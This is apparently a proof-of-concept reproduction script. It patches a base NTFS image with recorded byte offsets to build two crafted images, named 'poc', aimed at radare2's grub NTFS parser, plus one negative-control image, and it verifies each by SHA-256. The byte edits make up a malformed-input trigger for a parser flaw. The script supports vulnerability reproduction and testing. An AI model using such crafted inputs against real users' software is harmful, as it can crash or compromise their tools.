#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Rebuild the three NTFS images from base_grub.img by applying recorded byte edits.

base_grub.img: 2 MiB NTFS-ish image whose BPB total_sectors is zero, forcing the
grub NTFS reader (libr/fs/p/grub/fs/ntfs.c) instead of the native forensic reader.
Every edit below is the exact (offset, hex bytes) delta measured against the shipped
PoC; applying it must reproduce the recorded sha256 byte for byte.
"""
import hashlib, io, os, sys

HERE = os.path.dirname(os.path.abspath(__file__))
BASE = os.path.join(HERE, "base_grub.img")
BASE_SHA256 = "c164f63fc2dfb9863ce7d16eb66294f76435da77974d9868575ca15980aaac57"

EDITS = {
    "poc_atref.img": [
        (21968, "b1"),
        (21972, "5801"),
        (22312, "c1"),
        (22316, "18"),
        (22322, "18"),
        (22332, "18"),
        (22336, "c1"),
        (22340, "18"),
        (22346, "18"),
        (22356, "18"),
        (22360, "c1"),
        (22364, "18"),
        (22370, "18"),
        (22380, "18"),
        (22384, "c1"),
        (22388, "18"),
        (22394, "18"),
        (22404, "18"),
        (22408, "c1"),
        (22412, "18"),
        (22418, "18"),
        (22428, "18"),
        (22432, "c1"),
        (22436, "18"),
        (22442, "18"),
        (22452, "18"),
        (22456, "c1"),
        (22460, "18"),
        (22466, "18"),
        (22476, "18"),
        (22480, "c1"),
        (22484, "48"),
        (22490, "18"),
        (22496, "18"),
        (22500, "18"),
    ],
    "pocC.img": [
        (16444, "b003"),
        (16450, "00"),
        (16456, "00"),
        (16460, "00"),
        (16496, "00"),
        (16536, "00"),
        (16540, "00"),
        (16546, "00"),
        (16550, "00"),
        (16552, "00"),
        (16556, "00"),
        (16558, "00"),
        (16560, "00"),
        (16566, "00"),
        (16569, "00000000000000"),
        (16577, "00000000000000"),
        (16585, "00000000000000"),
        (16593, "00000000000000"),
        (16601, "00"),
        (16609, "00"),
        (16616, "00"),
        (16624, "000000"),
        (16628, "00"),
        (16630, "00"),
        (16632, "00"),
        (16640, "00"),
        (16644, "00"),
        (16648, "00"),
        (16650, "00"),
        (16654, "00"),
        (16664, "00"),
        (16672, "00"),
        (16681, "0000"),
        (16689, "0000"),
        (16697, "0000"),
        (16704, "000000"),
        (16712, "00"),
        (16716, "00"),
        (16720, "00"),
        (16722, "00"),
        (16726, "00"),
        (16744, "00"),
        (16753, "00"),
        (16760, "00"),
        (16768, "00"),
        (16776, "000000"),
        (16784, "00000000"),
        (17384, "20"),
        (17388, "18"),
        (17392, "01"),
    ],
    "neg_atref.img": [
        (21968, "b1"),
        (21972, "5801"),
        (22312, "c1"),
        (22316, "18"),
        (22322, "18"),
        (22332, "18"),
        (22336, "c1"),
        (22340, "18"),
        (22346, "18"),
        (22356, "18"),
        (22360, "c1"),
        (22364, "18"),
        (22370, "18"),
        (22380, "18"),
        (22384, "c1"),
        (22388, "18"),
        (22394, "18"),
        (22404, "18"),
        (22408, "c1"),
        (22412, "18"),
        (22418, "18"),
        (22428, "18"),
        (22432, "c1"),
        (22436, "18"),
        (22442, "18"),
        (22452, "18"),
        (22456, "c1"),
        (22460, "18"),
        (22466, "18"),
        (22476, "18"),
        (22480, "ff"),
        (22484, "48"),
        (22490, "18"),
        (22496, "18"),
        (22500, "18"),
    ],
}

EXPECT = {
    "poc_atref.img": "ffda80ae8e815b83239d5624b7eefa0f1ffcf0225a89eeea4e3ddc2aa6c78d0e",
    "pocC.img": "153ea444ece43c441e31f79d41b3cdfe53630fb02682c184bc4f8748771e34b3",
    "neg_atref.img": "c0a7aeea24653cf2a3815f0f47e21a1786aada21bee3cd7f91cfe6646961d903",
}


def main():
    outdir = sys.argv[1] if len(sys.argv) > 1 else HERE
    raw = io.open(BASE, "rb").read()
    got = hashlib.sha256(raw).hexdigest()
    if got != BASE_SHA256:
        sys.exit("base_grub.img sha256 mismatch: %s" % got)
    for name, ed in EDITS.items():
        buf = bytearray(raw)
        for off, hx in ed:
            data = bytes.fromhex(hx)
            buf[off:off + len(data)] = data
        path = os.path.join(outdir, name)
        io.open(path, "wb").write(bytes(buf))
        h = hashlib.sha256(bytes(buf)).hexdigest()
        status = "OK" if h == EXPECT[name] else "MISMATCH"
        print("%s %s %s" % (status, name, h))
        if status != "OK":
            sys.exit(1)


if __name__ == "__main__":
    main()
